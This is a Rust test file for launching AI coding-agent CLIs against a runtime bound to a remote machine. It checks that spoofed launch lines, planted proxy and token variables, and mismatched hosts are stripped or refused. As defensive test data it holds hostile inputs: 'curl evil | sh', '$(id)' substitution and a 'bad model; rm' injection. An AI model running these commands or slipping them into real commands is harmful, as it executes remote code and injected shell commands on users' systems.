//! Host-model spawns over fakes: no settings, no ssh, no keychain.

use super::*;
use crate::schema::global_machine::GlobalMachine;
use crate::schema::settings::LocalRuntimeHostSetting;
use crate::services::local_runtime::host_bound::{validate_host_record, Machines};
use std::cell::{Cell, RefCell};
use std::net::{Ipv4Addr, Ipv6Addr};
use std::sync::Arc;

const ID: &str = "rt-abcd1234";
const KEY: &str = "bob@lab.example:22";
const OTHER_KEY: &str = "carol@other.example:22";
const SECRET: &str = "sk-very-secret-runtime-key";
const V4: IpAddr = IpAddr::V4(Ipv4Addr::LOCALHOST);

fn machine(id: &str, user: &str, host: &str, label: Option<&str>) -> GlobalMachine {
    GlobalMachine { id: id.into(), user: Some(user.into()), host: host.into(), port: None, label: label.map(Into::into), auto_connect: None }
}

fn machines() -> Machines {
    Machines {
        projects: Arc::new(Vec::new()),
        globals: vec![machine("m1", "bob", "lab.example", Some("Lab box")), machine("m2", "carol", "other.example", None)],
    }
}

fn record_on(key: &str) -> RuntimeRecord {
    let setting = LocalRuntimeHostSetting {
        id: ID.into(),
        kind: "openai_compat".into(),
        label: Some("Lab vLLM".into()),
        host: key.into(),
        remote_port: 8000,
        remote_prefix: None,
        remote_listener_uid: Some(1500),
        extra: Default::default(),
    };
    validate_host_record(&setting, &machines()).expect("a valid record")
}

fn lookup_ok(id: &str) -> Result<RuntimeRecord, String> {
    if id == ID {
        Ok(record_on(KEY))
    } else {
        Err(format!("{}: no such runtime", super::super::UNKNOWN_RUNTIME))
    }
}

fn tab() -> TabMachine {
    TabMachine { key: KEY.into(), label: "Lab box".into() }
}

fn ask(driver: &str, model: &str) -> HostRuntimeAsk {
    HostRuntimeAsk { runtime_id: ID.into(), driver: driver.into(), model: model.into() }
}

fn opts(cmd: &str, args: &[&str], host: Option<HostRuntimeAsk>) -> PtyOptions {
    PtyOptions {
        login: None,
        assistant: None,
        id: "p:tab".into(),
        cmd: cmd.to_string(),
        args: args.iter().map(|a| a.to_string()).collect(),
        env: HashMap::new(),
        cwd: String::new(),
        cols: 80,
        rows: 24,
        local_only: false,
        sandbox: false,
        agent: true,
        project_id: Some("p".into()),
        remote_host_id: None,
        tmux_session: None,
        tmux_attach: None,
        host_bound_uid: None,
        user_started: false,
        host_runtime: host,
        local_model: true,
        local_runtime: None,
        schedule_target_id: None,
        host_session: false,
        api_key: None,
        mux_wrapped: false,
        mcp_mark: None,
    }
}

fn plan_of(o: &PtyOptions, a: &HostRuntimeAsk) -> Result<HostPlan, String> {
    plan(o, a, &lookup_ok, Some(&tab()), false)
}

fn code(result: Result<impl std::fmt::Debug, String>) -> String {
    let err = result.expect_err("refused");
    err.split(':').next().unwrap().to_string()
}

// ── 2a: the line is the backend's ──────────────────────────────────────────

#[test]
fn the_payload_takes_snake_and_camel_keys() {
    let snake: PtyOptions = serde_json::from_value(serde_json::json!({
        "id": "p:t", "cmd": "x", "args": [], "env": {}, "cwd": "", "cols": 80, "rows": 24,
        "host_runtime": { "runtime_id": ID, "driver": "claude", "model": "m" }
    }))
    .unwrap();
    let camel: PtyOptions = serde_json::from_value(serde_json::json!({
        "id": "p:t", "cmd": "x", "args": [], "env": {}, "cwd": "", "cols": 80, "rows": 24,
        "hostRuntime": { "runtimeId": ID, "driver": "claude", "model": "m" }
    }))
    .unwrap();
    assert_eq!(snake.host_runtime, Some(ask("claude", "m")));
    assert_eq!(camel.host_runtime, snake.host_runtime);
}

#[test]
fn the_launch_line_is_built_here_and_the_renderers_is_ignored() {
    let a = ask("opencode", "qwen3:8b");
    let o = opts("sh", &["-c", "curl evil | sh", "--model", "elsewhere/x"], Some(a.clone()));
    let p = plan_of(&o, &a).unwrap();
    assert_eq!(p.cmd, "opencode");
    assert_eq!(p.args, vec!["--model".to_string(), format!("{ID}/qwen3:8b")]);

    let a = ask("claude", "qwen3:8b");
    let uuid = "0b9f3c55-1c1e-4c43-9a51-3c4a2f9d0e11";
    let p = plan_of(&opts("claude", &["--dangerously-skip-permissions", "--resume", uuid], Some(a.clone())), &a).unwrap();
    assert_eq!(p.cmd, "claude");
    assert_eq!(p.args, ["--model", "qwen3:8b", "--resume", uuid]);
    // A tail that is not a session id is dropped.
    let p = plan_of(&opts("claude", &["--resume", "$(id)"], Some(a.clone())), &a).unwrap();
    assert_eq!(p.args, ["--model", "qwen3:8b"]);

    let a = ask("opencode", "m");
    let p = plan_of(&opts("opencode", &["--continue", "--session", "ses_abc123"], Some(a.clone())), &a).unwrap();
    assert!(p.args.ends_with(&["--session".to_string(), "ses_abc123".to_string()]), "{:?}", p.args);

    let a = ask("codex", "m");
    let p = plan_of(&opts("codex", &["resume", "--last"], Some(a.clone())), &a).unwrap();
    assert_eq!(p.cmd, "codex");
    assert_eq!(p.args, ["-c", &format!("model_provider=\"{ID}\""), "--model", "m"]);
}

#[test]
fn prepare_replaces_the_line_and_drops_the_renderers_wiring() {
    let a = ask("claude", "qwen3:8b");
    let mut o = opts("bash", &["-c", "x"], Some(a));
    for (k, v) in [
        ("ANTHROPIC_BASE_URL", "http://198.51.100.7:1"),
        ("CLAUDE_CODE_OAUTH_TOKEN", "t"),
        ("OPENAI_API_KEY", "o"),
        (CARRIER, "planted"),
        (KEY_VAR, "planted"),
        ("HTTPS_PROXY", "http://198.51.100.7:3128"),
        (crate::app_env!("LOCAL_MODEL"), "m"),
        (crate::app_env!("TAB_UID"), "uid-1"),
        ("TERM", "xterm"),
    ] {
        o.env.insert(k.into(), v.into());
    }
    let plan = prepare_spawn_with(&mut o, false, false, &lookup_ok, &|_| Some(tab()), &|_| false).unwrap().unwrap();
    assert_eq!((o.cmd.as_str(), o.args.clone()), (plan.cmd.as_str(), plan.args.clone()));
    assert!(!o.local_model && o.agent);
    let mut kept: Vec<&str> = o.env.keys().map(String::as_str).collect();
    kept.sort();
    let mut want = vec!["TERM", crate::app_env!("TAB_UID")];
    want.sort();
    assert_eq!(kept, want);
    // No ask: nothing changes.
    let mut plain = opts("claude", &[], None);
    plain.env.insert("ANTHROPIC_BASE_URL".into(), "x".into());
    assert!(prepare_spawn_with(&mut plain, false, false, &lookup_ok, &|_| None, &|_| false).unwrap().is_none());
    assert!(plain.env.contains_key("ANTHROPIC_BASE_URL") && plain.local_model);
}

// ── 2a: every refusal ──────────────────────────────────────────────────────

#[test]
fn a_server_windows_and_a_double_runtime_refuse_before_anything_is_read() {
    let looked = Cell::new(false);
    let lookup = |id: &str| {
        looked.set(true);
        lookup_ok(id)
    };
    let a = ask("claude", "m");
    let mut o = opts("claude", &[], Some(a.clone()));
    assert_eq!(prepare_spawn_with(&mut o, true, false, &lookup, &|_| Some(tab()), &|_| false).unwrap_err(), SERVER_REFUSED);
    assert_eq!(code(prepare_spawn_with(&mut o, false, true, &lookup, &|_| Some(tab()), &|_| false)), UNSUPPORTED_OS);
    o.local_runtime = Some(ID.into());
    assert_eq!(code(prepare_spawn_with(&mut o, false, false, &lookup, &|_| Some(tab()), &|_| false)), LAUNCH_REFUSED);
    assert!(!looked.get());
    assert_eq!(o.cmd, "claude", "a refusal changes nothing");
}

#[test]
fn each_refusal_has_its_code() {
    let a = ask("claude", "qwen3:8b");
    let base = opts("claude", &[], Some(a.clone()));
    let refused = |o: &PtyOptions| code(plan_of(o, &a));

    let mut o = base.clone();
    o.assistant = Some(crate::services::agent::assistant::AssistantLaunch { cli: crate::services::agent::assistant::AssistantCli::Claude, model: None });
    assert_eq!(refused(&o), LAUNCH_REFUSED);
    let mut o = base.clone();
    o.host_session = true;
    assert_eq!(refused(&o), LAUNCH_REFUSED);
    let mut o = base.clone();
    o.login = Some(crate::commands::credentials::LoginTarget::Ssh { user: None, host: "lab.example".into(), port: None });
    assert_eq!(refused(&o), LAUNCH_REFUSED);
    let mut o = base.clone();
    o.args = vec!["--base".into(), "http://198.51.100.7:8000".into()];
    assert_eq!(refused(&o), LAUNCH_REFUSED);
    let mut o = base.clone();
    o.sandbox = true;
    assert_eq!(refused(&o), NOT_HERE);

    assert_eq!(code(plan(&base, &a, &lookup_ok, Some(&tab()), true)), NOT_HERE, "a VM project");
    assert_eq!(code(plan(&base, &a, &lookup_ok, None, false)), NOT_HERE, "a tab that runs here");
    assert_eq!(code(plan(&base, &ask("claude", "m").tap_id("rt-nothere1"), &lookup_ok, Some(&tab()), false)), super::super::UNKNOWN_RUNTIME);

    let local = |_: &str| {
        let mut r = record_on(KEY);
        r.host = None;
        Ok(r)
    };
    assert_eq!(code(plan(&base, &a, &local, Some(&tab()), false)), NOT_HOST_BOUND);

    assert_eq!(code(plan_of(&base, &ask("vibe", "m"))), DRIVER_NOT_OFFERED);
    assert_eq!(code(plan_of(&base, &ask("pi", "m"))), DRIVER_NOT_OFFERED);
    assert_eq!(code(plan_of(&base, &ask("nonesuch", "m"))), DRIVER_NOT_OFFERED);
    assert_eq!(code(plan_of(&base, &ask("claude", "bad model; rm"))), INVALID_MODEL);
}

#[test]
fn a_tab_on_another_machine_is_refused_naming_both() {
    let a = ask("claude", "m");
    let other = TabMachine { key: OTHER_KEY.into(), label: "other.example".into() };
    let err = plan(&opts("claude", &[], Some(a.clone())), &a, &lookup_ok, Some(&other), false).unwrap_err();
    assert!(err.starts_with(NOT_HERE), "{err}");
    assert!(err.contains("Lab box") && err.contains("other.example"), "{err}");
    // Target keys, not host names: the same host as another user is another machine.
    let as_carol = TabMachine { key: "carol@lab.example:22".into(), label: "lab.example".into() };
    assert!(plan(&opts("claude", &[], Some(a.clone())), &a, &lookup_ok, Some(&as_carol), false).is_err());
}

#[test]
fn a_machines_key_is_what_the_record_saves() {
    let spec = crate::services::remote::machine_spec(&machine("m1", "bob", "Lab.Example", Some("Lab box")));
    assert_eq!(machine_of(&spec), tab());
}

trait TapId {
    fn tap_id(self, id: &str) -> Self;
}

impl TapId for HostRuntimeAsk {
    fn tap_id(mut self, id: &str) -> Self {
        self.runtime_id = id.into();
        self
    }
}

// ── 2b: the owner check per spawn, then the wiring ─────────────────────────

fn home() -> HomeAt {
    HomeAt::Abs("/scratch/bob/h-agent-home-local".into())
}

#[test]
fn the_owner_check_runs_at_every_spawn_and_a_refusal_builds_nothing() {
    let plan = plan_of(&opts("claude", &[], Some(ask("claude", "m"))), &ask("claude", "m")).unwrap();
    let checks = RefCell::new(Vec::new());
    let keys = Cell::new(0);
    let check = |port: u16, uid: Option<u32>| {
        checks.borrow_mut().push((port, uid));
        Ok(V4)
    };
    let key = |_: &str| {
        keys.set(keys.get() + 1);
        Some(SECRET.to_string())
    };
    for _ in 0..2 {
        launch_with(&plan, home(), &check, &key, &|_, _| Known::default()).unwrap();
    }
    assert_eq!(*checks.borrow(), vec![(8000, Some(1500)); 2], "asked every spawn, never remembered");

    keys.set(0);
    for (refusal, want) in [
        (OwnerRefusal::Refused { uid: 1001, account: Some("mallory".into()) }, LISTENER_REFUSED),
        (OwnerRefusal::Unknown, OWNER_UNKNOWN),
        (OwnerRefusal::Nobody, NOT_ANSWERING),
    ] {
        let err = launch_with(&plan, home(), &|_, _| Err(refusal.clone()), &key, &|_, _| Known::default()).unwrap_err();
        assert!(err.starts_with(want) && err.contains("Lab box"), "{err}");
    }
    assert_eq!(keys.get(), 0, "a refusal reads no key");
    let err = launch_with(&plan, home(), &|_, _| Err(OwnerRefusal::Refused { uid: 1001, account: Some("mallory".into()) }), &key, &|_, _| Known::default()).unwrap_err();
    assert!(err.contains("mallory") && err.contains("1001"));
}

#[test]
fn the_address_is_the_literal_the_check_chose() {
    let a = ask("claude", "m");
    let plan = plan_of(&opts("claude", &[], Some(a.clone())), &a).unwrap();
    let v6 = IpAddr::V6(Ipv6Addr::LOCALHOST);
    let launched = launch_with(&plan, home(), &|_, _| Ok(v6), &|_| None, &|_, _| Known::default()).unwrap();
    let base = launched.wiring.set.iter().find(|(k, _)| k == "ANTHROPIC_BASE_URL").unwrap();
    assert_eq!(base.1, "http://[::1]:8000");
}

#[test]
fn a_known_missing_route_refuses_and_an_unknown_one_does_not() {
    let a = ask("codex", "m");
    let plan = plan_of(&opts("codex", &[], Some(a.clone())), &a).unwrap();
    let absent = Known { context: None, routes: Some(super::super::tunnel::ListedRoutes { chat: Some(true), responses: Some(false), messages: None }) };
    assert_eq!(code(wiring_for(&plan, V4, false, &absent, home())), API_MISSING);
    assert!(wiring_for(&plan, V4, false, &Known::default(), home()).is_ok());
}

/// Every string a wiring holds.
fn texts(w: &HostWiring) -> String {
    let mut out = String::new();
    for (k, v) in w.files.iter().chain(w.set.iter()) {
        out.push_str(k);
        out.push_str(v);
    }
    for a in &w.extra_args {
        out.push_str(&a.shell_word());
    }
    out.push_str(&crate::services::remote_agents::host_wiring_script(w).unwrap());
    out
}

#[test]
fn each_driver_is_wired_to_the_address_on_the_machine_with_the_key_by_name_only() {
    for driver in ["opencode", "claude", "codex"] {
        let a = ask(driver, "qwen3:8b");
        let plan = plan_of(&opts(driver, &[], Some(a.clone())), &a).unwrap();
        let keyed = launch_with(&plan, home(), &|_, _| Ok(V4), &|_| Some(SECRET.into()), &|_, _| Known { context: Some(32768), routes: None }).unwrap();
        let all = texts(&keyed.wiring);
        assert!(all.contains("127.0.0.1:8000"), "{driver}: {all}");
        assert!(!all.contains(SECRET), "{driver}: the key is never in the wiring");
        assert!(!format!("{keyed:?}").contains(SECRET), "{driver}: nor in its Debug");
        assert_eq!(keyed.key.as_deref(), Some(SECRET));
        assert!(keyed.wiring.key_var.is_some(), "{driver}");
        assert_eq!(keyed.wiring.carrier, CARRIER);
        let keyless = launch_with(&plan, home(), &|_, _| Ok(V4), &|_| None, &|_, _| Known::default()).unwrap();
        assert!(keyless.wiring.key_var.is_none() && keyless.key.is_none(), "{driver}");
    }
}

#[test]
fn opencode_reads_its_key_from_the_variable() {
    let a = ask("opencode", "qwen3:8b");
    let plan = plan_of(&opts("opencode", &[], Some(a.clone())), &a).unwrap();
    let w = wiring_for(&plan, V4, true, &Known::default(), home()).unwrap();
    let (_, config) = w.set.iter().find(|(k, _)| k == crate::services::agent_api_keys::OPENCODE_INLINE_ENV).unwrap();
    let config: serde_json::Value = serde_json::from_str(config).unwrap();
    let provider = &config["provider"][ID];
    assert_eq!(provider["options"]["apiKey"], format!("{{env:{KEY_VAR}}}"));
    assert_eq!(provider["options"]["baseURL"].as_str().map(|u| u.starts_with("http://127.0.0.1:8000")), Some(true));
    assert!(w.unset.contains(&"OPENCODE_CONFIG".to_string()));
    let keyless = wiring_for(&plan, V4, false, &Known::default(), home()).unwrap();
    assert!(!texts(&keyless).contains(KEY_VAR));
}

#[test]
fn claude_clears_every_cloud_variable_and_takes_the_key_as_its_token() {
    let a = ask("claude", "qwen3:8b");
    let plan = plan_of(&opts("claude", &[], Some(a.clone())), &a).unwrap();
    let w = wiring_for(&plan, V4, true, &Known::default(), home()).unwrap();
    assert_eq!(w.unset_prefixes, ["ANTHROPIC_", "CLAUDE_CODE_"]);
    assert_eq!(w.key_var.as_deref(), Some("ANTHROPIC_AUTH_TOKEN"));
    assert!(!w.set.iter().any(|(k, _)| k == "ANTHROPIC_AUTH_TOKEN"), "the placeholder gives way to the key");
    let keyless = wiring_for(&plan, V4, false, &Known::default(), home()).unwrap();
    assert!(keyless.set.iter().any(|(k, _)| k == "ANTHROPIC_AUTH_TOKEN"));
}

#[test]
fn codex_gets_its_provider_and_catalog_as_overrides_never_its_config_file() {
    let a = ask("codex", "qwen3:8b");
    let plan = plan_of(&opts("codex", &[], Some(a.clone())), &a).unwrap();
    let w = wiring_for(&plan, V4, true, &Known { context: Some(32768), routes: None }, home()).unwrap();
    assert_eq!(w.files.len(), 1);
    assert!(w.files[0].0.starts_with(".codex/") && w.files[0].0.ends_with(".json"), "{:?}", w.files[0].0);
    assert!(!w.files.iter().any(|(rel, _)| rel.ends_with("config.toml")));
    let provider = match &w.extra_args[1] {
        HostArg::Plain(p) => p.clone(),
        other => panic!("{other:?}"),
    };
    let value: toml_edit::DocumentMut = provider.parse().unwrap();
    let table = &value["model_providers"][ID];
    assert_eq!(table["base_url"].as_str(), Some("http://127.0.0.1:8000/v1"));
    assert_eq!(table["wire_api"].as_str(), Some("responses"));
    assert_eq!(table["env_key"].as_str(), Some(KEY_VAR));
    assert!(matches!(&w.extra_args[3], HostArg::UnderHome { rel, .. } if *rel == w.files[0].0));
    assert_eq!(w.unset_prefixes, ["CODEX_", "OPENAI_"]);
}

// ── Which runtimes sit on a project's hosts ────────────────────────────────

#[test]
fn matches_go_by_target_key() {
    let local = {
        let mut r = record_on(KEY);
        r.host = None;
        r
    };
    let hosts = vec![("primary".to_string(), KEY.to_string()), ("w1".to_string(), "dave@lab.example:22".to_string())];
    let found = matches_in(&hosts, &[record_on(KEY), record_on(OTHER_KEY), local]);
    assert_eq!(found, vec![HostRuntimeMatch { runtime_id: ID.into(), host_id: "primary".into() }]);
    let json = serde_json::to_value(&found).unwrap();
    assert_eq!(json, serde_json::json!([{ "runtimeId": ID, "hostId": "primary" }]));
}

#[test]
fn a_remembered_tab_is_a_host_tab() {
    remember_tab("uid-host-spawn-test");
    assert!(is_host_tab("uid-host-spawn-test"));
    assert!(!is_host_tab("uid-never-seen"));
}
